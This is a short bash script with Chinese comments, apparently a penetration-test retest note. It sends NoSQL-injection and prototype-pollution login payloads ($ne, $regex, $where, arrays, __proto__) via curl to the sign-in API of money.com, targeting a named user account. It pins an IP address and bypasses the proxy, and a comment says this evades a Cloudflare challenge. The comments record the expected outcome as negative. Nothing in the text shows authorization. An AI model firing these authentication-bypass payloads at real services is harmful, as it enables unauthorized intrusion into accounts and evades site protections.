# 阴性复测矩阵（有界，约 30 请求）
R=(--noproxy '*' --resolve money.com:443:13.33.67.115)
for d in '{"email":{"$ne":null},"password":"x"}' \
         '{"email":"adam.hardy@money.com","password":{"$ne":null}}' \
         '{"email":{"$regex":"^adam"},"password":"x"}' \
         '{"email":{"$where":"1==1"},"password":"x"}' \
         '{"email":["adam.hardy@money.com"],"password":"x"}' \
         '{"email":true,"password":"x"}' \
         '{"email":null,"password":"x"}' \
         '{"email":"adam.hardy@money.com","password":"x","__proto__":{"a":1}}'; do
  curl -sk -m 30 "${R[@]}" -H 'Content-Type: application/json' --data-binary "$d" \
    -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' https://money.com/user/api/signin
done
# 期望：全部 200 54 ≈0.3s，无差异 → 阴性
# form 变体同法：-H 'Content-Type: application/x-www-form-urlencoded' --data-binary 'email[$ne]=x&password=x' → 同样 200/54
# signin_state：非字符串 email 一律 {"state":"not_exists"}（50B）
# 注意：起手务必 --noproxy '*'，否则被 Cloudflare managed challenge（403 Just a moment）